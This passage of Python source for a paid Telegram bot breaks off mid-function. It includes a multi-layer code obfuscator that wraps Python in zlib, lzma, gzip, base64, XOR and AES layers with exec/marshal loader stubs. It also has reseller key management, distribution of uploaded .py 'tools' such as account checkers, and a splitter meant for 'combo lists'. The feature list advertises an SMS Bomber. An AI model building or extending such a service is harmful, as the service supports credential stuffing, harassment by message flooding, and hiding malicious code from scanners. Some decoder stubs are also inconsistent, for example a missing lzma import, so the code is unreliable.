                final_output_data = base64.b16encode(lzma_intermediate)
            elif method == 33:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                lzma_intermediate = lzma.compress(compressed_intermediate)
                final_output_data = base64.b32encode(lzma_intermediate)
            elif method == 34:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                lzma_intermediate = lzma.compress(compressed_intermediate)
                final_output_data = base64.b64encode(lzma_intermediate)
            elif method == 35:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                gzip_intermediate = gzip.compress(compressed_intermediate)
                final_output_data = base64.b16encode(gzip_intermediate)
            elif method == 36:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                gzip_intermediate = gzip.compress(compressed_intermediate)
                final_output_data = base64.b32encode(gzip_intermediate)
            elif method == 37:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                gzip_intermediate = gzip.compress(compressed_intermediate)
                final_output_data = base64.b64encode(gzip_intermediate)
            elif method == 38:
                zlib_data = zlib.compress(current_data_for_iteration)
                lzma_data = lzma.compress(zlib_data)
                gzip_data = gzip.compress(lzma_data)
                final_output_data = base64.b16encode(gzip_data)
            elif method == 39:
                zlib_data = zlib.compress(current_data_for_iteration)
                lzma_data = lzma.compress(zlib_data)
                gzip_data = gzip.compress(lzma_data)
                final_output_data = base64.b32encode(gzip_data)
            elif method == 40:
                zlib_data = zlib.compress(current_data_for_iteration)
                lzma_data = lzma.compress(zlib_data)
                gzip_data = gzip.compress(lzma_data)
                final_output_data = base64.b64encode(gzip_data)
            elif method == 41:
                final_output_data = base64.b64encode(current_data_for_iteration)
            elif method == 42:
                if iteration == 0:
                    temp_data = zlib.compress(current_data_for_iteration)
                    temp_data = lzma.compress(temp_data)
                    temp_data = aes_encrypt(temp_data)
                    final_output_data = base64.b64encode(temp_data)
                else:
                    temp_data = base64.b64decode(current_data_for_iteration)
                    temp_data = aes_decrypt(temp_data, AES_KEY)
                    temp_data = lzma.decompress(temp_data)
                    temp_data = zlib.decompress(temp_data)
                    temp_data = zlib.compress(temp_data)
                    temp_data = lzma.compress(temp_data)
                    temp_data = aes_encrypt(temp_data)
                    final_output_data = base64.b64encode(temp_data)
            elif method == 44:
                if iteration == 0:
                    xor_key = os.urandom(32)
                    xor_key_for_decoder = base64.b64encode(xor_key)
                else:
                    xor_key = base64.b64decode(xor_key_for_decoder)

                def xor_encrypt_inner(data_bytes, key_bytes):
                    return bytes([b ^ key_bytes[idx % len(key_bytes)] for idx, b in enumerate(data_bytes)])
                
                temp_data = zlib.compress(current_data_for_iteration)
                temp_data = lzma.compress(temp_data)
                temp_data = gzip.compress(temp_data)
                temp_data = xor_encrypt_inner(temp_data, xor_key)
                temp_data = aes_encrypt(temp_data)
                final_output_data = base64.b64encode(temp_data)
            else:
                raise ValueError(f"Invalid or unhandled method number for iteration {iteration+1}: {method}")

        except Exception as e:
            logging.error(f"Error during encryption step (method {method}, iteration {iteration+1}): {e}")
            raise

    await asyncio.sleep(0.1)

    if method == 44:
        return (final_output_data, xor_key_for_decoder)
    return final_output_data

def generate_decoder_stub(method, aes_key_bytes=None, xor_key_encoded=None):
    aes_key_str_repr = repr(aes_key_bytes) if aes_key_bytes else repr(b'')

    if method == 1:
        return "import marshal\nexec(marshal.loads({}))"
    elif method == 2:
        return "import zlib\nexec(zlib.decompress({}).decode())"
    elif method == 3:
        return "import base64\nexec(base64.b16decode({}).decode())"
    elif method == 4:
        return "import base64\nexec(base64.b32decode({}).decode())"
    elif method == 5:
        return "import base64\nexec(base64.b64decode({}).decode())"
    elif method == 6:
        return "import lzma\nexec(lzma.decompress({}).decode())"
    elif method == 7:
        return "import gzip\nexec(gzip.decompress({}).decode())"
    elif method == 8:
        return "import zlib, base64\nexec(zlib.decompress(base64.b16decode({})).decode())"
    elif method == 9:
        return "import zlib, base64\nexec(zlib.decompress(base64.b32decode({})).decode())"
    elif method == 10:
        return "import zlib, base64\nexec(zlib.decompress(base64.b64decode({})).decode())"
    elif method == 11:
        return "import gzip, base64\nexec(gzip.decompress(base64.b16decode({})).decode())"
    elif method == 12:
        return "import gzip, base64\nexec(gzip.decompress(base64.b32decode({})).decode())"
    elif method == 13:
        return "import gzip, base64\nexec(gzip.decompress(base64.b64decode({})).decode())"
    elif method == 14:
        return "import lzma, base64\nexec(lzma.decompress(base64.b16decode({})).decode())"
    elif method == 15:
        return "import lzma, base64\nexec(lzma.decompress(base64.b32decode({})).decode())"
    elif method == 16:
        return "import lzma, base64\nexec(lzma.decompress(base64.b64decode({})).decode())"
    elif method == 17:
        return "import marshal, zlib\nexec(marshal.loads(zlib.decompress({})))"
    elif method == 18:
        return "import marshal, gzip\nexec(marshal.loads(gzip.decompress({})))"
    elif method == 19:
        return "import marshal, lzma\nexec(marshal.loads(lzma.decompress({})))"
    elif method == 20:
        return "import marshal, base64\nexec(marshal.loads(base64.b16decode({})))"
    elif method == 21:
        return "import marshal, base64\nexec(marshal.loads(base64.b32decode({})))"
    elif method == 22:
        return "import marshal, base64\nexec(marshal.loads(base64.b64decode({})))"
    elif method == 23:
        return "import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b16decode({}))))"
    elif method == 24:
        return "import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b32decode({}))))"
    elif method == 25:
        return "import marshal, zlib, base64\nexec(marshal.loads(zlib.decompress(base64.b64decode({}))))"
    elif method == 26:
        return "import marshal, lzma, base64\nexec(marshal.loads(lzma.decompress(base64.b16decode({}))))"
    elif method == 27:
        return "import marshal, lzma, base64\nexec(marshal.loads(lzma.decompress(base64.b32decode({}))))"
    elif method == 28:
        return "import marshal, lzma, base64\nexec(marshal.loads(lzma.decompress(base64.b64decode({}))))"
    elif method == 29:
        return "import marshal, gzip, base64\nexec(marshal.loads(gzip.decompress(base64.b16decode({}))))"
    elif method == 30:
        return "import marshal, gzip, base64\nexec(marshal.loads(gzip.decompress(base64.b32decode({}))))"
    elif method == 31:
        return "import marshal, gzip, base64\nexec(marshal.loads(gzip.decompress(base64.b64decode({}))))"
    elif method == 32:
        return f"""
import marshal, zlib, lzma, base64
data = {{0}}
data = base64.b16decode(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 33:
        return f"""
import marshal, zlib, lzma, base64
data = {{0}}
data = base64.b32decode(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 34:
        return f"""
import marshal, zlib, lzma, base64
data = {{0}}
data = base64.b64decode(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 35:
        return f"""
import marshal, zlib, gzip, base64
data = {{0}}
data = base64.b16decode(data)
data = gzip.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 36:
        return f"""
import marshal, zlib, gzip, base64
data = {{0}}
data = base64.b32decode(data)
data = gzip.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 37:
        return f"""
import marshal, zlib, gzip, base64
data = {{0}}
data = base64.b64decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 38:
        return f"""
import marshal, zlib, lzma, gzip, base64
data = {{0}}
data = base64.b16decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 39:
        return f"""
import marshal, zlib, lzma, gzip, base64
data = {{0}}
data = base64.b32decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 40:
        return f"""
import marshal, zlib, lzma, gzip, base64
data = {{0}}
data = base64.b64decode(data)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 41:
        return "import base64\nexec(base64.b64decode({}).decode())"
    elif method == 42:
        return f"""
import marshal, zlib, lzma, base64, hashlib
from Crypto.Cipher import AES

AES_KEY = {aes_key_str_repr}

def aes_decrypt(data):
    nonce = data[:16]
    tag = data[16:32]
    ciphertext = data[32:]
    cipher = AES.new(hashlib.sha256(AES_KEY).digest()[:32], AES.MODE_EAX, nonce)
    return cipher.decrypt_and_verify(ciphertext, tag)

data = {{0}}
data = base64.b64decode(data)
data = aes_decrypt(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    elif method == 44:
        return f"""
import marshal, zlib, lzma, gzip, base64, hashlib
from Crypto.Cipher import AES

AES_KEY = {aes_key_str_repr}
XOR_KEY = base64.b64decode({repr(xor_key_encoded)})

def xor_decrypt(data, key):
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def aes_decrypt(data):
    nonce = data[:16]
    tag = data[16:32]
    ciphertext = data[32:]
    cipher = AES.new(hashlib.sha256(AES_KEY).digest()[:32], AES.MODE_EAX, nonce)
    return cipher.decrypt_and_verify(ciphertext, tag)

data = {{0}}
data = base64.b64decode(data)
data = aes_decrypt(data)
data = xor_decrypt(data, XOR_KEY)
data = gzip.decompress(data)
data = lzma.decompress(data)
data = zlib.decompress(data)
exec(marshal.loads(data))
"""
    else:
        raise ValueError("Invalid method!")

# ==================== KEY GENERATION ====================
async def generate_key_command(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "reseller"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! You do not have permission to generate keys.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! You do not have permission to generate keys.", parse_mode="Markdown")
        return

    if update.callback_query and update.callback_query.data == "admin_gen_key_multi":
        AWAITING_KEY_COUNT.add(user_id)
        message_text = (
            "🗝️ Generate Multiple Access Keys 🗝️\n\n"
            "Please send the *number of keys* you wish to generate (e.g., `5`, `10`).\n"
            "You will then be prompted for the duration for *each* of these keys.\n\n"
            "💡 *Max 20 keys at once to avoid spam.*"
        )
        keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
        reply_markup = InlineKeyboardMarkup(keyboard)

        if update.callback_query:
            await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
        else:
            await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
        return

    AWAITING_KEY_DURATION.add(user_id)
    message_text = (
        "🔑 Generate New Access Key 🔑\n\n"
        "Please send the *duration* for this key.\n"
        "✨ *Examples:*\n"
        "• `2m` for 2 minutes\n"
        "• `10m` for 10 minutes\n"
        "• `1h` for 1 hour\n"
        "• `1d` for 1 day\n"
        "• `3d` for 3 days\n"
        "• `7d` for 7 days\n"
        "• `lifetime` for permanent access\n\n"
        "💡 *Format*: Number followed by `m`, `h`, or `d` (e.g., `5d`)."
    )
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_key_count(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_KEY_COUNT:
        return

    try:
        key_count = int(update.message.text.strip())
        if not (1 <= key_count <= 20):
            await update.message.reply_text("⚠️ Please enter a number between `1` and `20` for the key count.", parse_mode="Markdown")
            return
        
        context.user_data['keys_to_generate_count'] = key_count
        AWAITING_KEY_COUNT.discard(user_id)
        AWAITING_KEY_DURATION.add(user_id)

        message_text = (
            f"✅ You've chosen to generate *{key_count}* keys.\n\n"
            "Now, please send the *duration* for *each* of these keys.\n"
            "✨ *Examples:*\n"
            "• `2m` for 2 minutes\n"
            "• `10m` for 10 minutes\n"
            "• `1h` for 1 hour\n"
            "• `1d` for 1 day\n"
            "• `3d` for 3 days\n"
            "• `7d` for 7 days\n"
            "• `lifetime` for permanent access\n\n"
            "💡 *Format*: Number followed by `m`, `h`, or `d` (e.g., `5d`)."
        )
        keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await update.message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

    except ValueError:
        await update.message.reply_text("❌ *Invalid input!* Please send a valid *number* for the key count.", parse_mode="Markdown")

async def handle_key_duration(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_KEY_DURATION:
        return

    duration_text = update.message.text.strip().lower()
    
    expires_at = None
    expiry_text = ""
    days = 0

    if duration_text == "lifetime":
        expires_at = None
        expiry_text = "🌟 Lifetime"
        days = 999999
    else:
        match = re.match(r"(\d+)([mdh])", duration_text)
        if not match:
            await update.message.reply_text("❌ *Invalid format!* Please use `Xd`, `Xh`, `Xm`, or `lifetime` (e.g., `3d`, `24h`, `60m`).", parse_mode="Markdown")
            return

        value = int(match[1])
        unit = match[2]
        
        delta = datetime.timedelta()
        if unit == 'd':
            delta = datetime.timedelta(days=value)
            expiry_text = f"🗓️ {value} day{'s' if value != 1 else ''}"
            days = value
        elif unit == 'h':
            delta = datetime.timedelta(hours=value)
            expiry_text = f"⏰ {value} hour{'s' if value != 1 else ''}"
            days = value / 24
        elif unit == 'm':
            delta = datetime.timedelta(minutes=value)
            expiry_text = f"⏱️ {value} minute{'s' if value != 1 else ''}"
            days = value / (24 * 60)

        expires_at = (datetime.datetime.now() + delta).timestamp()

    num_keys_to_generate = context.user_data.get('keys_to_generate_count', 1)
    generated_by = user_id

    generated_keys_output = []
    for _ in range(num_keys_to_generate):
        while True:
            key = f"{KEY_PREFIX}{random.randint(100000, 999999)}"
            if key not in ACCESS_KEYS and key not in USED_KEYS:
                break

        ACCESS_KEYS[key] = {
            "expires_at": expires_at,
            "days": days,
            "created_by": user_id,
            "created_at": datetime.datetime.now().isoformat(),
            "auto_approve": AUTO_APPROVE_KEYS
        }
        generated_keys_output.append(f"`{key}`")
        logging.info(f"User {user_id} generated key {key} with {days} validity")

    if not AUTO_APPROVE_KEYS:
        await context.bot.send_message(
            chat_id=ADMIN_ID,
            text=f"📋 *Pending Keys for Approval* 📋\n\n"
                 f"👤 Generated by: `{user_id}`\n"
                 f"🔑 Keys:\n{chr(10).join(generated_keys_output)}\n"
                 f"⏳ Duration: {expiry_text}\n\n"
                 f"✅ Type `/approve_keys` to approve these keys.",
            parse_mode="Markdown"
        )
        await update.message.reply_text(
            f"⏳ Keys have been submitted for approval!\n\n"
            f"The admin will review and approve your keys shortly.\n\n"
            f"You will be notified once approved.",
            parse_mode="Markdown"
        )
    else:
        save_access()
        await send_key_message(update, generated_keys_output, expiry_text, num_keys_to_generate)

    AWAITING_KEY_DURATION.discard(user_id)
    context.user_data.pop('keys_to_generate_count', None)

async def send_key_message(update: Update, generated_keys_output: list, expiry_text: str, num_keys_to_generate: int):
    if num_keys_to_generate > 1:
        key_message_header = f"🎉 {num_keys_to_generate} Keys Generated Successfully! 🎉\n\n"
        key_message_list = "\n".join(generated_keys_output)
        key_message_footer = (
            f"\n⏳ Validity (each): {expiry_text}\n"
            f"📝 Status: One-time use\n"
            f"📅 Created On: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"✨ *Share these keys with your users to grant them access!*"
        )
        key_message = key_message_header + key_message_list + key_message_footer
    else:
        key_message = (
            "🎊 NEW KEY CREATED! 🎊\n\n"
            "🔐 Access Key Details:\n"
            f"• Key: `{generated_keys_output[0]}`\n"
            f"• Duration: {expiry_text}\n"
            f"• Usage: Single activation\n"
            f"• Generated: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}\n\n"
            "⚡ Premium Features Unlocked:\n"
            "✓ File Generation (500 lines)\n"
            "✓ Python Encryptor\n"
            "✓ SMS Bomber\n"
            "✓ Proxy Checker\n"
            "✓ Roblox Checker\n"
            "✓ Player Lookup\n"
            "✓ File Processor\n"
            "✓ Split TXT Tool\n"
            "✓ Python Tools Generator\n\n"
            "📩 Share this key with your user to grant premium access!"
        )

    keyboard = [[InlineKeyboardButton("⬅️ Back to Main Menu", callback_data="back_to_main_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    await update.message.reply_text(key_message, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== AUTO-APPROVE KEY SYSTEM ====================
async def toggle_auto_approve(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
        else:
            await update.message.reply_text("❌ Access Denied! Only owner can toggle auto-approve.", parse_mode="Markdown")
        return

    global AUTO_APPROVE_KEYS
    AUTO_APPROVE_KEYS = not AUTO_APPROVE_KEYS
    
    status = "ON ✅" if AUTO_APPROVE_KEYS else "OFF ❌"
    
    message = f"🔄 Auto-Approve Keys is now: {status}\n\n"
    if AUTO_APPROVE_KEYS:
        message += "New keys will be automatically approved and usable immediately."
    else:
        message += "New keys will require admin approval before they can be used."
    
    if update.callback_query:
        await update.callback_query.answer()
        await update.callback_query.message.edit_text(message, parse_mode="Markdown")
    else:
        await update.message.reply_text(message, parse_mode="Markdown")

async def approve_pending_keys(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        await update.message.reply_text("❌ Access Denied! Only owner can approve keys.", parse_mode="Markdown")
        return

    pending_keys = []
    for key, key_data in ACCESS_KEYS.items():
        if key_data.get('auto_approve') == False:
            pending_keys.append(key)
            key_data['auto_approve'] = True
    
    if pending_keys:
        save_access()
        await update.message.reply_text(
            f"✅ Approved {len(pending_keys)} pending key(s)!\n\n"
            f"Keys: {', '.join(pending_keys)}",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text(
            "📋 No pending keys found.\n\n"
            "All keys have already been approved or auto-approve is ON.",
            parse_mode="Markdown"
        )

# ==================== PYTHON TOOLS GENERATOR ====================
async def python_tools(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "reseller"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text(
                "❌ Access Denied! Only resellers and admin can upload Python tools.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "❌ Access Denied! Only resellers and admin can upload Python tools.",
                parse_mode="Markdown"
            )
        return

    AWAITING_TOOL_UPLOAD.add(user_id)
    
    message_text = (
        "🐍 *Python Tools Generator* 🐍\n\n"
        "Upload Python tools that users can generate.\n\n"
        "📁 *Instructions:*\n"
        "1. Upload your `.py` file\n"
        "2. Enter a name for this tool\n"
        "3. Users can then generate this tool\n\n"
        "📋 *Example:* Upload `codm.py` → Name it `CODM Tool`\n\n"
        "Upload your Python file now:"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_tool_upload(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_TOOL_UPLOAD:
        return

    document = update.message.document
    if not document.file_name.endswith('.py'):
        await update.message.reply_text("❌ Please upload a `.py` Python file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        
        context.user_data['tool_content'] = content
        context.user_data['tool_original_name'] = document.file_name
        AWAITING_TOOL_UPLOAD.discard(user_id)
        AWAITING_TOOL_NAME.add(user_id)
        
        await update.message.reply_text(
            f"✅ File uploaded: `{document.file_name}`\n\n"
            f"Now enter a name/description for this tool:\n"
            f"📝 *Example:* `CODM Account Checker`\n\n"
            f"Send the tool name now:",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_TOOL_UPLOAD.discard(user_id)

async def handle_tool_name(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_TOOL_NAME:
        return

    tool_name = update.message.text.strip()
    if not tool_name:
        await update.message.reply_text("❌ Please enter a valid tool name!", parse_mode="Markdown")
        return

    tool_content = context.user_data.get('tool_content')
    original_name = context.user_data.get('tool_original_name')
    
    if not tool_content:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_TOOL_NAME.discard(user_id)
        return

    if not hasattr(context.bot_data, 'available_tools'):
        context.bot_data['available_tools'] = {}
    
    safe_name = re.sub(r'[^a-zA-Z0-9_\-]', '_', tool_name)
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    saved_filename = f"{safe_name}_{timestamp}.py"
    saved_filepath = TOOLS_DIR / saved_filename
    
    with open(saved_filepath, 'wb') as f:
        f.write(tool_content)
    
    context.bot_data['available_tools'][saved_filename] = {
        'name': tool_name,
        'original': original_name,
        'uploaded_by': user_id,
        'uploaded_at': datetime.datetime.now().isoformat(),
        'filename': saved_filename
    }
    
    await update.message.reply_text(
        f"✅ Tool Saved! ✅\n\n"
        f"📁 Tool Name: `{tool_name}`\n"
        f"📄 Original File: `{original_name}`\n"
        f"🔖 Saved As: `{saved_filename}`\n\n"
        f"✨ *Users can now generate this tool from the Generate menu!*",
        parse_mode="Markdown"
    )
    
    AWAITING_TOOL_NAME.discard(user_id)
    context.user_data.pop('tool_content', None)
    context.user_data.pop('tool_original_name', None)
    await start(update, context)

# ==================== GENERATE TOOLS MENU ====================
async def generate_tools_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    
    if not hasattr(context.bot_data, 'available_tools'):
        context.bot_data['available_tools'] = {}
    
    if not context.bot_data['available_tools']:
        keyboard = [[InlineKeyboardButton("⬅️ Back", callback_data="show_generate_menu")]]
        await current_message.edit_text(
            "🐍 *Python Tools*\n\n"
            "📦 No Python tools available yet.\n\n"
            "💡 *How to get tools:*\n"
            "• Resellers can upload .py files\n"
            "• Tools appear here after upload\n\n"
            "Check back later for new tools!",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode="Markdown"
        )
        return
    
    keyboard = []
    for tool_id, tool_info in context.bot_data['available_tools'].items():
        keyboard.append([InlineKeyboardButton(f"🐍 {tool_info['name']}", callback_data=f"gen_tool:{tool_id}")])
    
    keyboard.append([InlineKeyboardButton("⬅️ Back", callback_data="show_generate_menu")])
    
    await current_message.edit_text(
        "🐍 *Available Python Tools* 🐍\n\n"
        "Select a tool to generate:",
        reply_markup=InlineKeyboardMarkup(keyboard),
        parse_mode="Markdown"
    )

async def generate_python_tool(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    if not has_access(user_id):
        await query.message.edit_text(
            "🔒 Premium Access Required!\n\n"
            "You need premium access to generate Python tools.\n"
            "Contact @Tanongmoto to purchase access.",
            parse_mode="Markdown"
        )
        return
    
    tool_id = query.data.replace("gen_tool:", "")
    
    if not hasattr(context.bot_data, 'available_tools'):
        context.bot_data['available_tools'] = {}
    
    if tool_id not in context.bot_data['available_tools']:
        await query.message.edit_text(
            "❌ Tool not found!\n\n"
            "This tool may have been removed.",
            parse_mode="Markdown"
        )
        return
    
    tool_info = context.bot_data['available_tools'][tool_id]
    tool_path = TOOLS_DIR / tool_id
    
    if not tool_path.exists():
        await query.message.edit_text(
            "❌ Tool file missing!\n\n"
            "Please contact the administrator.",
            parse_mode="Markdown"
        )
        return
    
    try:
        with open(tool_path, 'rb') as f:
            await query.message.reply_document(
                document=InputFile(f, filename=tool_info['original']),
                caption=f"🐍 *Python Tool: {tool_info['name']}*\n\n"
                       f"📄 Original: `{tool_info['original']}`\n"
                       f"👤 Uploaded by: `{tool_info['uploaded_by']}`\n\n"
                       f"✨ *Generated by {BOT_DISPLAY_NAME}*",
                parse_mode="Markdown"
            )
        
        await query.message.edit_text(
            f"✅ Tool Generated!\n\n"
            f"📁 `{tool_info['original']}` has been sent to you.",
            parse_mode="Markdown"
        )
        
        await start(update, context, edit_message_id=query.message.message_id)
        
    except Exception as e:
        await query.message.edit_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")

# ==================== SPLIT TXT FUNCTIONS ====================
async def split_txt(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Split TXT tool.\n"
                "Contact @Tanongmoto to purchase access.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Split TXT tool.\n"
                "Contact @Tanongmoto to purchase access.",
                parse_mode="Markdown"
            )
        return

    AWAITING_SPLIT_FILE.add(user_id)
    
    message_text = (
        "✂️ *Split TXT Tool* ✂️\n\n"
        "Split a large text file into multiple smaller files.\n\n"
        "📋 *Step 1:*\n"
        "Please upload your `.txt` file.\n\n"
        "📁 *Supported:* Any .txt file\n"
        "⚠️ *Note:* Max file size: 50MB\n\n"
        "💡 *Use case:* Split large combo lists into smaller batches."
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_split_file(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SPLIT_FILE:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    if document.file_size > 50 * 1024 * 1024:
        await update.message.reply_text(
            "❌ File too large!\n\n"
            "Maximum file size is 50MB.\n"
            "Please split your file locally first.",
            parse_mode="Markdown"
        )
        AWAITING_SPLIT_FILE.discard(user_id)
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        file_content = content.decode('utf-8', errors='ignore')
        
        lines = [l for l in file_content.split('\n') if l.strip()]
        total_lines = len(lines)
        
        if total_lines == 0:
            await update.message.reply_text("❌ File is empty!", parse_mode="Markdown")
            AWAITING_SPLIT_FILE.discard(user_id)
            return
        
        context.user_data['split_content'] = file_content
        context.user_data['split_filename'] = document.file_name
        context.user_data['split_total_lines'] = total_lines
        AWAITING_SPLIT_FILE.discard(user_id)
        AWAITING_SPLIT_LINES.add(user_id)
        
        await update.message.reply_text(
            f"✅ File loaded: `{document.file_name}`\n"
            f"📊 Total lines: `{total_lines:,}`\n\n"
            f"Now enter the number of lines per split file:\n"
            f"📝 *Range:* 100 - 10,000 lines\n"
            f"💡 *Recommended:* 500-2000 lines per file\n\n"
            f"Send the number:",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_SPLIT_FILE.discard(user_id)

async def handle_split_lines(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SPLIT_LINES:
        return

    try:
        lines_per_file = int(update.message.text.strip())
        if lines_per_file < 100 or lines_per_file > 10000:
            await update.message.reply_text(
                "❌ Invalid number!\n\n"
                "Please enter a number between **100** and **10,000** lines per file.",
                parse_mode="Markdown"
            )
            return
    except ValueError:
        await update.message.reply_text(
            "❌ Invalid input!\n\n"
            "Please enter a valid number.",
            parse_mode="Markdown"
        )
        return

    file_content = context.user_data.get('split_content')
    original_filename = context.user_data.get('split_filename', 'file')
    total_lines = context.user_data.get('split_total_lines', 0)
    
    if not file_content:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_SPLIT_LINES.discard(user_id)
        return

    lines = file_content.split('\n')
    total_parts = (len(lines) + lines_per_file - 1) // lines_per_file
    
    AWAITING_SPLIT_LINES.discard(user_id)
    
    progress_msg = await update.message.reply_text(
        f"✂️ *Splitting file...* ✂️\n\n"
        f"📄 Original: `{original_filename}`\n"
        f"📊 Total lines: `{total_lines:,}`\n"
        f"✂️ Lines per file: `{lines_per_file:,}`\n"
        f"📁 Total parts: `{total_parts}`\n\n"
        f"⏳ Processing and creating ZIP archive...",
        parse_mode="Markdown"
    )
    
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    base_name = os.path.splitext(original_filename)[0]
    
    parts = split_file_content(file_content, lines_per_file)
    
    zip_filename = f"{base_name}_split_{timestamp}.zip"
    zip_filepath = GENERATED_DIR / zip_filename
    
    try:
        with zipfile.ZipFile(zip_filepath, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for i, part_content in enumerate(parts, 1):
                part_filename = f"{base_name}_part_{i:03d}.txt"
                zipf.writestr(part_filename, part_content)
        
        await progress_msg.edit_text(
            f"✅ *Split Complete!* ✅\n\n"
            f"📄 Original: `{original_filename}`\n"
            f"📊 Total lines: `{total_lines:,}`\n"
            f"✂️ Lines per file: `{lines_per_file:,}`\n"
            f"📁 Total parts: `{len(parts)}`\n"
            f"📦 Format: ZIP archive\n\n"
            f"📎 File: `{zip_filename}`\n\n"
            f"✨ *Your split files are ready!*",
            parse_mode="Markdown"
        )
        
        with open(zip_filepath, 'rb') as f:
            await update.message.reply_document(
